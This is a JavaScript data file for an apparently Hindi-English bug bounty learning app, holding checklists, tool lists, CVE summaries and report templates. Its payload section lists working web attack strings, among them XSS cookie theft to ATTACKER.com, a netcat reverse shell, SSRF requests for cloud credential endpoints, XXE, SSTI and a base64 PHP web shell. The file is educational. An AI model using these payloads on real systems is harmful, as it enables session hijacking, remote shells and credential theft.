// data_core.js — BV.BBH v3

const CATEGORIES = {
  bugbounty:{ name:"Bug Bounty", icon:"◈", c:"cg", accent:"var(--g)",   desc:"Web vulns, recon, XSS, SQLi, SSRF — earn money legally", tools:45 },
  redteam:  { name:"Red Teaming",icon:"◆", c:"cr", accent:"var(--red)", desc:"APT simulation, C2, lateral movement, AD attacks", tools:38 },
  pentest:  { name:"Pentesting", icon:"◎", c:"co", accent:"var(--ora)", desc:"Full pentest methodology, network, web, reporting", tools:42 },
  webapp:   { name:"Web App",    icon:"◇", c:"cb", accent:"var(--blu)", desc:"OWASP Top 10, API security, injection attacks", tools:35 },
  network:  { name:"Network",    icon:"▣", c:"ct", accent:"var(--tea)", desc:"Sniffing, MITM, wireless, pivoting, DNS attacks", tools:28 },
  mobile:   { name:"Mobile",     icon:"▤", c:"cp", accent:"var(--pur)", desc:"Android/iOS reversing, Frida, cert pinning bypass", tools:22 },
  cloud:    { name:"Cloud",      icon:"▥", c:"cb", accent:"var(--blu)", desc:"AWS/GCP/Azure misconfigs, IAM, S3, K8s", tools:30 },
  osint:    { name:"OSINT",      icon:"◉", c:"cy", accent:"var(--yel)", desc:"Passive recon, SOCMINT, breach data, dark web", tools:25 },
  exploit:  { name:"Exploit Dev",icon:"⬟", c:"cr", accent:"var(--red)", desc:"Buffer overflow, ROP, heap exploits, fuzzing", tools:20 },
  malware:  { name:"Malware",    icon:"◐", c:"co", accent:"var(--ora)", desc:"Static/dynamic analysis, YARA, sandbox", tools:18 },
  forensics:{ name:"Forensics",  icon:"◑", c:"ct", accent:"var(--tea)", desc:"Disk, memory, log analysis, incident response", tools:15 },
};

// ── BEGINNER DATA ──────────────────────────────────────────
const BEGINNER_STEPS = [
  {
    num:1, title:"Pehle Basics Sikho", color:"green",
    desc:"Programming, networking, aur OS ki basic knowledge chahiye. Python seekho — hacking ka sabse important language hai.",
    resources:["Python 3 Beginner Course (CS50P — FREE)", "Networking Fundamentals (Professor Messer)", "Linux Command Line (overthewire.org/wargames/bandit)"],
    time:"1-2 months",
    tools:["Python 3","Linux Terminal","VSCode"]
  },
  {
    num:2, title:"Web Technologies Samjho", color:"blue",
    desc:"HTTP protocol, HTML, JavaScript, cookies, sessions — in sab ko samjhe bina web hacking impossible hai.",
    resources:["HTTP ko samjho (MDN Web Docs)", "Burp Suite ka official tutorial", "OWASP Web Security Testing Guide (FREE PDF)"],
    time:"2-3 weeks",
    tools:["Burp Suite Community (FREE)","Firefox Developer Tools","Postman"]
  },
  {
    num:3, title:"Practice Labs (Legal Hacking)", color:"orange",
    desc:"Real sites pe practice karna illegal hai. Pehle CTF aur labs mein seekho — yeh specifically banaye gaye practice ke liye.",
    resources:["PortSwigger Web Security Academy (100% FREE)", "TryHackMe — Beginner paths", "HackTheBox Starting Point (free)"],
    time:"1-3 months",
    tools:["TryHackMe (free tier)","PortSwigger Labs","DVWA (local setup)"]
  },
  {
    num:4, title:"Bug Bounty Platforms Join Karo", color:"purple",
    desc:"Pehla bug submit karna bada moment hota hai. HackerOne se shuru karo — wahan publicly disclosed reports padho aur seekho.",
    resources:["HackerOne — hackerone.com", "Bugcrowd — bugcrowd.com", "Intigriti — intigriti.com"],
    time:"Jab ready feel karo",
    tools:["Burp Suite","nuclei","subfinder"]
  },
  {
    num:5, title:"Community Join Karo", color:"teal",
    desc:"Discord servers, Twitter/X pe security researchers follow karo, writeups padho. Community se bahut kuch seekhne ko milta hai.",
    resources:["NahamSec Discord", "Bug Bounty Hunter Discord", "Twitter: @NahamSec @TomNomNom @hacks_zach follow karo"],
    time:"Always",
    tools:["Discord","Twitter/X","YouTube"]
  }
];

const BEGINNER_TOOLS = [
  { name:"Burp Suite Community", use:"HTTP traffic intercept, modify, replay. MOST IMPORTANT tool.", free:true, install:"portswigger.net/burp/communitydownload", cat:"Web" },
  { name:"nmap", use:"Port scanning, service detection. Network ka X-ray.", free:true, install:"nmap.org (Linux: sudo apt install nmap)", cat:"Network" },
  { name:"subfinder", use:"Subdomains dhundh nikalo.", free:true, install:"go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest", cat:"Recon" },
  { name:"ffuf", use:"Directory/file fuzzing — hidden pages dhundho.", free:true, install:"go install github.com/ffuf/ffuf/v2@latest", cat:"Fuzzing" },
  { name:"nuclei", use:"1-click vulnerability scanner with 9000+ templates.", free:true, install:"go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest", cat:"Scanner" },
  { name:"sqlmap", use:"SQL injection automatic testing.", free:true, install:"sudo apt install sqlmap", cat:"Exploitation" },
  { name:"dalfox", use:"XSS automatic scanner.", free:true, install:"go install github.com/hahwul/dalfox/v2@latest", cat:"XSS" },
  { name:"httpx", use:"HTTP probing — live hosts check karo.", free:true, install:"go install github.com/projectdiscovery/httpx/cmd/httpx@latest", cat:"Recon" },
  { name:"Kali Linux", use:"Hacking ke liye best OS — sab tools pre-installed.", free:true, install:"kali.org/get-kali (VM ya USB se)", cat:"OS" },
  { name:"Wireshark", use:"Network packets dekho — traffic analysis.", free:true, install:"wireshark.org", cat:"Network" },
  { name:"Metasploit", use:"Exploitation framework — CVEs ke liye.", free:true, install:"metasploit.com (Kali mein pre-installed)", cat:"Exploitation" },
  { name:"John the Ripper", use:"Password hash cracking.", free:true, install:"sudo apt install john", cat:"Passwords" },
];

// ── CHECKLISTS ──────────────────────────────────────────────
const CHECKLISTS = {
  bugbounty:{
    title:"Bug Bounty Checklist",
    sections:[
      { title:"Pre-Engagement", color:"green", items:[
        {id:"bb1",text:"Program scope padha aur samjha",sub:"In-scope domains, excluded assets, rules"},
        {id:"bb2",text:"Previous disclosed reports dekhe",sub:"HackerOne/Bugcrowd pe publicly disclosed reports"},
        {id:"bb3",text:"VRT (Vulnerability Rating Taxonomy) padha",sub:"Kaunsa bug kitne ka hai"},
        {id:"bb4",text:"Testing environment ready kiya",sub:"Burp Suite, note-taking setup"},
      ]},
      { title:"Recon", color:"blue", items:[
        {id:"bb5",text:"Passive subdomain enumeration",sub:"subfinder, amass, crt.sh, chaos"},
        {id:"bb6",text:"DNS records + zone transfer try",sub:"dig, dnsx, dnsrecon"},
        {id:"bb7",text:"Google Dorking",sub:"site:, inurl:, filetype: operators"},
        {id:"bb8",text:"GitHub/GitLab dorking",sub:"Leaked secrets, API keys"},
        {id:"bb9",text:"Shodan/Censys fingerprinting",sub:"Open ports, exposed services"},
        {id:"bb10",text:"JS file endpoint extraction",sub:"linkfinder, secretfinder"},
        {id:"bb11",text:"Wayback Machine + GAU URLs",sub:"Historical endpoints"},
        {id:"bb12",text:"Parameter discovery",sub:"paramspider, arjun"},
      ]},
      { title:"Vulnerability Testing", color:"red", items:[
        {id:"bb13",text:"XSS — reflected, stored, DOM",sub:"dalfox, manual testing"},
        {id:"bb14",text:"SQL Injection — all inputs",sub:"sqlmap -r, manual payloads"},
        {id:"bb15",text:"SSRF — URL params, webhooks",sub:"Burp Collaborator/interactsh"},
        {id:"bb16",text:"IDOR — numeric IDs, UUIDs",sub:"Autorize Burp extension"},
        {id:"bb17",text:"Authentication bypass",sub:"JWT attacks, OAuth flaws"},
        {id:"bb18",text:"File upload security",sub:"Extension bypass, MIME type"},
        {id:"bb19",text:"Business logic flaws",sub:"Price manipulation, race conditions"},
        {id:"bb20",text:"Rate limiting — login, OTP",sub:"Burp Intruder"},
        {id:"bb21",text:"Subdomain takeover",sub:"subjack, nuclei templates"},
        {id:"bb22",text:"CORS misconfiguration",sub:"Origin header manipulation"},
        {id:"bb23",text:"Security headers check",sub:"CSP, HSTS, X-Frame-Options"},
        {id:"bb24",text:"SSTI in template inputs",sub:"{{7*7}} test karo"},
        {id:"bb25",text:"XXE in XML uploads/inputs",sub:"File read via XXE"},
      ]},
      { title:"Reporting", color:"yellow", items:[
        {id:"bb26",text:"Harmless PoC banaya",sub:"No data destruction"},
        {id:"bb27",text:"CVSS score calculate kiya",sub:"cvss-calculator.io"},
        {id:"bb28",text:"Clear steps to reproduce",sub:"Step by step, screenshots"},
        {id:"bb29",text:"Impact clearly describe kiya",sub:"Business + technical impact"},
        {id:"bb30",text:"Remediation recommendations",sub:"Specific fix suggestions"},
      ]}
    ]
  },
  redteam:{
    title:"Red Team Checklist",
    sections:[
      { title:"Planning", color:"red", items:[
        {id:"rt1",text:"Rules of Engagement signed",sub:"Authorized scope, TTPs, time window"},
        {id:"rt2",text:"Emergency contact established",sub:"Blue team deconfliction"},
        {id:"rt3",text:"C2 infrastructure ready",sub:"Domain fronting, redirectors"},
        {id:"rt4",text:"OPSEC measures verified",sub:"VPN, clean VM, anonymous infra"},
      ]},
      { title:"Initial Access", color:"orange", items:[
        {id:"rt5",text:"Phishing campaign prepared",sub:"GoPhish, evilginx2, lures"},
        {id:"rt6",text:"Perimeter exposed services",sub:"Unpatched, default creds"},
        {id:"rt7",text:"Password spray tried",sub:"Valid usernames, common passes"},
        {id:"rt8",text:"VPN/remote access portals",sub:"Citrix, RDP, VPN portals"},
      ]},
      { title:"Post Exploitation", color:"red", items:[
        {id:"rt9",text:"Local privilege escalation",sub:"winPEAS, linPEAS"},
        {id:"rt10",text:"Credential dumping",sub:"Mimikatz, LaZagne, LSASS"},
        {id:"rt11",text:"Lateral movement",sub:"Pass-the-hash, PSExec, WMI"},
        {id:"rt12",text:"Persistence established",sub:"Registry, sched tasks, WMI"},
        {id:"rt13",text:"Domain escalation",sub:"Kerberoasting, DCSync, BloodHound"},
        {id:"rt14",text:"Data exfiltration simulated",sub:"DNS exfil, C2 upload"},
        {id:"rt15",text:"Defense evasion",sub:"AV bypass, LOLbins"},
      ]},
      { title:"Reporting", color:"blue", items:[
        {id:"rt16",text:"Attack timeline documented",sub:"Every action with timestamp"},
        {id:"rt17",text:"Evidence preserved",sub:"Screenshots, logs, artifacts"},
        {id:"rt18",text:"Remediation priorities set",sub:"By impact level"},
      ]}
    ]
  },
  pentest:{
    title:"Pentest Checklist",
    sections:[
      { title:"Pre-Auth & Scoping", color:"green", items:[
        {id:"pt1",text:"Pentest agreement signed",sub:"Legal authorization, MoA/SoW"},
        {id:"pt2",text:"Scope confirmed in writing",sub:"IP ranges, domains, exclusions"},
        {id:"pt3",text:"Testing window agreed",sub:"Dates, times, maintenance windows"},
        {id:"pt4",text:"Emergency contact noted",sub:"In case of system disruption"},
      ]},
      { title:"Network Testing", color:"orange", items:[
        {id:"pt5",text:"Full port scan done",sub:"nmap -p- or rustscan"},
        {id:"pt6",text:"Service version detection",sub:"nmap -sV -sC"},
        {id:"pt7",text:"Default credentials checked",sub:"Routers, printers, cameras"},
        {id:"pt8",text:"SMB vulnerabilities",sub:"EternalBlue, PrintNightmare"},
        {id:"pt9",text:"SSL/TLS weaknesses",sub:"POODLE, weak ciphers, expired certs"},
        {id:"pt10",text:"SNMP community strings",sub:"Public/private enumeration"},
      ]},
      { title:"Active Directory", color:"red", items:[
        {id:"pt11",text:"BloodHound data collected",sub:"SharpHound all collection"},
        {id:"pt12",text:"Kerberoasting attempted",sub:"GetUserSPNs.py, Rubeus"},
        {id:"pt13",text:"AS-REP Roasting",sub:"Users without pre-auth"},
        {id:"pt14",text:"LLMNR/NBNS poisoning",sub:"Responder"},
        {id:"pt15",text:"Password policy checked",sub:"Lockout threshold, complexity"},
        {id:"pt16",text:"DCSync privileges",sub:"Domain escalation paths"},
      ]},
      { title:"Web Application", color:"purple", items:[
        {id:"pt17",text:"OWASP Top 10 tested",sub:"All 10 categories"},
        {id:"pt18",text:"Admin interfaces found",sub:"Default creds, unprotected panels"},
        {id:"pt19",text:"API security tested",sub:"Auth, rate limiting, BOLA"},
        {id:"pt20",text:"SSL certificate checked",sub:"Expiry, weak key"},
      ]}
    ]
  },
  webapp:{
    title:"Web App Testing Checklist",
    sections:[
      { title:"Recon", color:"blue", items:[
        {id:"wa1",text:"Tech stack identified",sub:"Wappalyzer, whatweb, headers"},
        {id:"wa2",text:"All endpoints mapped",sub:"Spider, JS analysis, sitemap"},
        {id:"wa3",text:"Input vectors identified",sub:"GET/POST params, headers, JSON"},
        {id:"wa4",text:"Auth mechanism noted",sub:"JWT, session, OAuth, API keys"},
      ]},
      { title:"OWASP Top 10", color:"red", items:[
        {id:"wa5",text:"A01: Broken Access Control",sub:"IDOR, path traversal, privilege escalation"},
        {id:"wa6",text:"A02: Cryptographic Failures",sub:"HTTPS, sensitive data exposure"},
        {id:"wa7",text:"A03: Injection (SQLi, SSTI, CMDi)",sub:"All user inputs tested"},
        {id:"wa8",text:"A04: Insecure Design",sub:"Business logic, race conditions"},
        {id:"wa9",text:"A05: Security Misconfiguration",sub:"Default creds, debug mode, error messages"},
        {id:"wa10",text:"A06: Vulnerable Components",sub:"Outdated libs, known CVEs"},
        {id:"wa11",text:"A07: Auth Failures",sub:"Weak passwords, session fixation, JWT"},
        {id:"wa12",text:"A08: Integrity Failures",sub:"Deserialization vulnerabilities"},
        {id:"wa13",text:"A09: Logging Failures",sub:"Insufficient logging, log injection"},
        {id:"wa14",text:"A10: SSRF",sub:"All URL parameters"},
      ]},
      { title:"Additional", color:"orange", items:[
        {id:"wa15",text:"CSRF on state-changing actions",sub:"Token presence, SameSite"},
        {id:"wa16",text:"CORS policy tested",sub:"Origin reflection, null origin"},
        {id:"wa17",text:"XXE in XML inputs",sub:"File read, SSRF via XXE"},
        {id:"wa18",text:"HTTP Request Smuggling",sub:"CL.TE, TE.CL variants"},
        {id:"wa19",text:"File upload security",sub:"Extension, MIME, path limits"},
        {id:"wa20",text:"Clickjacking / X-Frame",sub:"Sensitive pages in iframe?"},
      ]}
    ]
  }
};

// ── PAYLOADS ───────────────────────────────────────────────
const PAYLOADS = {
  xss_basic:{ title:"XSS — Basic", cat:"XSS", color:"red", items:[
    "<script>alert(document.domain)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "<svg/onload=alert(1)>",
    "<body onload=alert(1)>",
    "<iframe src=javascript:alert(1)>",
    "<input onfocus=alert(1) autofocus>",
    "<details open ontoggle=alert(1)>",
    "<video src=1 onerror=alert(1)>",
    "<math href=javascript:alert(1)>CLICK",
    "'-alert(1)-'",
    "\"><script>alert(1)</script>",
    "<img src=x onerror=alert`1`>",
    "<script>alert(String.fromCharCode(88,83,83))</script>",
  ]},
  xss_waf:{ title:"XSS — WAF Bypass", cat:"XSS", color:"red", items:[
    "<scr<script>ipt>alert(1)</scr</script>ipt>",
    "<<script>alert(1);//<</script>",
    "<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>",
    "<svg><script>alert&#40;1&#41;</script>",
    "%3Cscript%3Ealert(1)%3C/script%3E",
    "<IMG SRC=j&#X41vascript:alert(1)>",
    "<a href=javas&#9;cript:alert(1)>click",
    "<object data='data:text/html,<script>alert(1)</script>'>",
    "<svg><animate onbegin=alert(1) attributeName=x dur=1s>",
    "<!-- <img src=x --> <img src=x onerror=alert(1)>",
    "<script>window['ale'+'rt'](1)</script>",
    "eval(atob('YWxlcnQoMSk='))",
  ]},
  xss_steal:{ title:"XSS — Cookie Steal", cat:"XSS", color:"red", items:[
    "<script>fetch('https://ATTACKER.com?c='+document.cookie)</script>",
    "<script>new Image().src='https://ATTACKER.com/steal?c='+document.cookie</script>",
    "<img src=x onerror=\"this.src='https://ATTACKER.com/'+document.cookie\">",
    "<script>document.location='https://ATTACKER.com/?c='+document.cookie</script>",
    "<script>var x=new XMLHttpRequest();x.open('GET','https://ATTACKER.com?d='+btoa(document.body.innerHTML));x.send()</script>",
  ]},
  sqli_basic:{ title:"SQLi — Basic", cat:"SQLi", color:"orange", items:[
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "') OR ('1'='1",
    "\" OR \"1\"=\"1",
    "admin'--",
    "' OR 'x'='x",
    "1 OR 1=1",
    "1' ORDER BY 1--",
    "1' ORDER BY 100--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL--",
    "' AND SLEEP(5)--",
    "1; WAITFOR DELAY '0:0:5'--",
  ]},
  sqli_union:{ title:"SQLi — UNION", cat:"SQLi", color:"orange", items:[
    "1 UNION SELECT username,password FROM users--",
    "' UNION SELECT table_name,NULL FROM information_schema.tables--",
    "' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--",
    "' UNION SELECT @@version,NULL--",
    "' UNION SELECT user(),database()--",
    "' UNION SELECT 1,load_file('/etc/passwd')--",
    "' UNION ALL SELECT 1,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()--",
  ]},
  ssrf:{ title:"SSRF Payloads", cat:"SSRF", color:"purple", items:[
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/latest/user-data/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token",
    "http://100.100.100.200/latest/meta-data/",
    "http://127.0.0.1:22",
    "http://127.0.0.1:3306",
    "http://127.0.0.1:6379",
    "http://127.0.0.1:27017",
    "http://localhost:8080/admin",
    "file:///etc/passwd",
    "file:///etc/shadow",
    "file:///proc/net/tcp",
    "dict://127.0.0.1:6379/info",
    "gopher://127.0.0.1:6379/_FLUSHALL",
    "http://0x7f000001/",
    "http://2130706433/",
    "http://[::1]:80/",
  ]},
  lfi:{ title:"LFI / Path Traversal", cat:"LFI", color:"yellow", items:[
    "../../../etc/passwd",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252fetc%252fpasswd",
    "php://filter/read=convert.base64-encode/resource=index.php",
    "php://filter/convert.base64-encode/resource=../config.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4=",
    "/proc/self/environ",
    "/etc/shadow",
    "/var/log/apache2/access.log",
    "/var/log/nginx/access.log",
    "C:\\windows\\win.ini",
    "C:\\boot.ini",
    "phar://path/to/file.phar/path",
  ]},
  rce:{ title:"RCE / Command Injection", cat:"RCE", color:"red", items:[
    "; id",
    "| id",
    "` id`",
    "$(id)",
    "&& id",
    "|| id",
    "; cat /etc/passwd",
    "$(cat /etc/passwd)",
    "; curl http://ATTACKER.com/$(whoami)",
    "; nc -e /bin/sh ATTACKER.com 4444",
    "'; exec xp_cmdshell('whoami')--",
    "${IFS}cat${IFS}/etc/passwd",
    "%0Aid",
    "\\nid",
    "; ping -c 1 ATTACKER.com",
  ]},
  ssti:{ title:"SSTI (Template Injection)", cat:"SSTI", color:"purple", items:[
    "{{7*7}}",
    "${7*7}",
    "<%= 7*7 %>",
    "#{7*7}",
    "*{7*7}",
    "@(7+7)",
    "{{config}}",
    "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
    "{{''.__class__.__mro__[2].__subclasses__()}}",
    "{% for x in ().__class__.__base__.__subclasses__() %}{% if 'warning' in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{% endif %}{% endfor %}",
  ]},
  xxe:{ title:"XXE Injection", cat:"XXE", color:"teal", items:[
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]><foo>&xxe;</foo>",
    "<?xml version=\"1.0\"?><!DOCTYPE data [<!ENTITY xxe SYSTEM \"http://ATTACKER.com/xxe\">]><data>&xxe;</data>",
    "<?xml version=\"1.0\"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM \"http://ATTACKER.com/evil.dtd\">%xxe;]>",
    "<?xml version=\"1.0\" encoding=\"ISO-8859-1\"?><!DOCTYPE foo [<!ELEMENT foo ANY><!ENTITY xxe SYSTEM \"file:///etc/shadow\">]><foo>&xxe;</foo>",
  ]},
  redirect:{ title:"Open Redirect", cat:"Redirect", color:"blue", items:[
    "//evil.com",
    "https://evil.com",
    "/\\evil.com",
    "//evil.com/%2f..",
    "https:evil.com",
    "//google.com@evil.com",
    "javascript:alert(1)",
    "data:text/html,<script>alert(1)</script>",
    "///evil.com",
    "////evil.com",
    "https://target.com.evil.com",
    "%0d%0aLocation:https://evil.com",
    "/%09/evil.com",
  ]},
  jwt:{ title:"JWT Attack Payloads", cat:"JWT", color:"yellow", items:[
    "# alg:none attack\n{\"alg\":\"none\",\"typ\":\"JWT\"}",
    "# Weak secrets to try\nsecret\npassword\n123456\n\nkey\njwt_secret\nHS256",
    "# RS256 to HS256 confusion\n# Use public key as HMAC secret",
    "# null signature\nHEADER.PAYLOAD.",
    "# kid injection\n{\"kid\":\"../../dev/null\"}",
    "# jku header injection\n{\"jku\":\"https://attacker.com/jwks.json\"}",
  ]},
};

// ── CVE SAMPLES ────────────────────────────────────────────
const CVE_SAMPLES = [
  {id:"CVE-2021-44228",score:10.0,severity:"critical",product:"Apache Log4j2 (Log4Shell)",desc:"JNDI injection via user-controlled log data allows unauthenticated RCE. Most critical vulnerability of 2021. Still actively exploited.",vector:"AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"},
  {id:"CVE-2021-26855",score:9.8,severity:"critical",product:"Microsoft Exchange (ProxyLogon)",desc:"SSRF allows unauthenticated attacker to authenticate as Exchange server. Used in mass exploitation campaigns.",vector:"AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
  {id:"CVE-2020-1472",score:10.0,severity:"critical",product:"Microsoft Netlogon (Zerologon)",desc:"Cryptographic flaw allows attacker to reset Domain Controller machine account password with zero credentials.",vector:"AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"},
  {id:"CVE-2022-30190",score:7.8,severity:"high",product:"Microsoft MSDT (Follina)",desc:"RCE via specially crafted Office document. No macros needed. Exploited extensively in targeted attacks.",vector:"AV:L/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:H"},
  {id:"CVE-2021-34527",score:8.8,severity:"high",product:"Windows Print Spooler (PrintNightmare)",desc:"Print Spooler service allows remote code execution and local privilege escalation. Widespread exploitation.",vector:"AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"},
  {id:"CVE-2017-0144",score:9.3,severity:"critical",product:"Windows SMBv1 (EternalBlue/WannaCry)",desc:"SMB vulnerability used by WannaCry ransomware. RCE without authentication. NSA exploit leak.",vector:"AV:N/AC:M/PR:N/UI:N/S:U/C:C/I:C/A:C"},
  {id:"CVE-2019-19781",score:9.8,severity:"critical",product:"Citrix ADC/Gateway (Shitrix)",desc:"Path traversal allows unauthenticated RCE on Citrix NetScaler ADC. Mass exploitation within days of disclosure.",vector:"AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
  {id:"CVE-2022-22965",score:9.8,severity:"critical",product:"Spring Framework (Spring4Shell)",desc:"Data binding RCE on JDK 9+ with Tomcat WAR deployment. Critical Spring ecosystem vulnerability.",vector:"AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
  {id:"CVE-2023-44487",score:7.5,severity:"high",product:"HTTP/2 (Rapid Reset DDoS)",desc:"Zero-day DDoS using HTTP/2 rapid stream reset. Record-breaking attack traffic observed.",vector:"AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H"},
  {id:"CVE-2024-3400",score:10.0,severity:"critical",product:"Palo Alto PAN-OS GlobalProtect",desc:"Command injection in GlobalProtect gateway. Unauthenticated RCE. Exploited as zero-day in the wild.",vector:"AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H"},
  {id:"CVE-2023-23397",score:9.8,severity:"critical",product:"Microsoft Outlook (NTLM Relay)",desc:"Zero-click NTLM hash leakage via specially crafted email. Russian APT28 actively exploited this.",vector:"AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"},
  {id:"CVE-2022-0847",score:7.8,severity:"high",product:"Linux Kernel (Dirty Pipe)",desc:"Overwrite data in arbitrary read-only files via pipe. Local privilege escalation. Affects kernel 5.8+.",vector:"AV:L/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H"},
];

// ── REPORT TEMPLATES ───────────────────────────────────────
const REPORT_TEMPLATES = {
  bugbounty:`# [VULN_TYPE] — [target.com/endpoint]

## Vulnerability Details
- **Type:** [e.g. XSS / SQLi / SSRF / IDOR]
- **Severity:** Critical / High / Medium / Low
- **CVSS Score:** X.X (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N)
- **CWE:** CWE-XXX

## Summary
[1-2 sentences mein: kya vulnerability hai, kahan hai, aur kya impact hai]

## Affected Asset
- **URL:** https://target.com/vulnerable/endpoint  
- **Parameter:** [param_name]
- **Method:** GET / POST

## Steps to Reproduce

1. https://target.com pe navigate karo
2. [Login karo agar required]
3. [Specific page ya endpoint pe jao]
4. [Parameter mein yeh payload inject karo:]
   \`\`\`
   PAYLOAD_HERE
   \`\`\`
5. [Submit/Send karo]
6. **Expected Result:** [Normal behavior]
7. **Actual Result:** [Vulnerability triggered — alert box, data leak, etc.]

## Proof of Concept
\`\`\`
[PoC URL ya full HTTP request]
\`\`\`

[Screenshot/Video: attach karo]

## Impact
Yeh vulnerability ek attacker ko allow karti hai ki:
- [Specific action 1 — e.g. arbitrary JavaScript execute karna]
- [Specific action 2 — e.g. session cookies steal karna]  
- [Business impact — e.g. account takeover, data breach]

## Root Cause
[Technical reason — kyun yeh vulnerability exist karti hai, e.g. "User input sanitize nahi ho raha before HTML mein inject karne ke pehle."]

## Remediation
1. [Primary fix — e.g. Input ko HTML encode karo before output mein]
2. [Secondary fix — e.g. Content Security Policy implement karo]
3. [Framework/library update — e.g. DOMPurify use karo]

## References
- OWASP: https://owasp.org/www-community/attacks/[type]
- PortSwigger: https://portswigger.net/web-security/[topic]
- CWE: https://cwe.mitre.org/data/definitions/XXX.html

---
*Reported by: [Your Handle] | Date: ${new Date().toLocaleDateString("en-IN")} | Program: [Program Name]*
`,
  pentest:`# PENETRATION TEST REPORT
**CONFIDENTIAL**

---

**Client:** [Organization Name]  
**Engagement Date:** [Start] — [End]  
**Report Date:** ${new Date().toLocaleDateString("en-IN")}  
**Tester:** [Name / Company]  
**Report Version:** 1.0

---

## Executive Summary

[2-3 paragraphs mein overall findings ka summary. Business leadership ke liye likhein — technical jargon avoid karein. Overall risk rating batao.]

**Overall Risk: CRITICAL / HIGH / MEDIUM / LOW**

### Findings Summary

| # | Finding | Severity | Status |
|---|---------|----------|--------|
| 1 | [Finding Name] | Critical | Open |
| 2 | [Finding Name] | High | Open |

---

## Scope

**In-Scope:**
- Domains: [target.com, *.target.com]
- IP Ranges: [x.x.x.x/24]

**Out-of-Scope:**
- [List exclusions]

---

## Finding #1: [Vulnerability Name]

**Severity:** Critical  
**CVSS:** 9.8 (AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H)  
**Affected:** [host:port/path]

### Description
[Technical description]

### Evidence
[Screenshots, commands, output]

### Risk
[Business impact]

### Remediation
[Specific steps to fix]

---

## Methodology
Testing conducted per PTES / OWASP Testing Guide.

## Tools Used
Nmap, Burp Suite, Metasploit, [others]
`,
};

// ── RESOURCES ──────────────────────────────────────────────
const RESOURCES = [
  {icon:"🎓",title:"PortSwigger Web Security Academy",desc:"100% FREE. Web hacking seekhne ki best jagah. XSS se XXE tak sab labs free mein.",url:"https://portswigger.net/web-security",cat:"Learning",free:true},
  {icon:"🎮",title:"TryHackMe",desc:"Beginner friendly. Guided learning paths. Free tier available.",url:"https://tryhackme.com",cat:"Practice",free:true},
  {icon:"💀",title:"HackTheBox",desc:"Realistic machines. Starting Point free hai. Advanced users ke liye.",url:"https://hackthebox.com",cat:"Practice",free:true},
  {icon:"🐛",title:"HackerOne",desc:"Bug bounty platform #1. Program list, disclosed reports, learning resources.",url:"https://hackerone.com",cat:"Bug Bounty",free:true},
  {icon:"🐜",title:"Bugcrowd",desc:"Bug bounty + VDP programs. University program bhi hai.",url:"https://bugcrowd.com",cat:"Bug Bounty",free:true},
  {icon:"📖",title:"OWASP Testing Guide",desc:"Web application security testing ka Bible. Free PDF download.",url:"https://owasp.org/www-project-web-security-testing-guide/",cat:"Reference",free:true},
  {icon:"🔬",title:"PentesterLab",desc:"Hands-on web app hacking exercises. PRO version worth it.",url:"https://pentesterlab.com",cat:"Learning",free:true},
  {icon:"📺",title:"NahamSec (YouTube)",desc:"Bug bounty hunting tutorials. Beginner se advanced sab kuch.",url:"https://youtube.com/@NahamSec",cat:"Video",free:true},
  {icon:"📺",title:"IppSec (YouTube)",desc:"HackTheBox machine walkthroughs. Methodology sikhne ke liye best.",url:"https://youtube.com/@ippsec",cat:"Video",free:true},
  {icon:"📚",title:"HackTricks",desc:"Comprehensive hacking notes. Commands, techniques, tools sab.",url:"https://book.hacktricks.xyz",cat:"Reference",free:true},
  {icon:"⚡",title:"Exploit-DB",desc:"Public exploits database. CVE ke liye PoC dhundo.",url:"https://exploit-db.com",cat:"Reference",free:true},
  {icon:"🌐",title:"Shodan",desc:"Internet-connected devices search engine. OSINT ke liye must-have.",url:"https://shodan.io",cat:"OSINT",free:true},
  {icon:"📋",title:"SecLists",desc:"Wordlists for fuzzing, passwords, payloads. Every hacker needs this.",url:"https://github.com/danielmiessler/SecLists",cat:"Tools",free:true},
  {icon:"🧪",title:"VulnHub",desc:"Download vulnerable VMs. Practice locally, legally.",url:"https://vulnhub.com",cat:"Practice",free:true},
  {icon:"💬",title:"Hacking Discord Communities",desc:"NahamSec, Bug Bounty Hunter, TCM Security — join karo, seekho, network karo.",url:"https://discord.gg/bugbounty",cat:"Community",free:true},
];
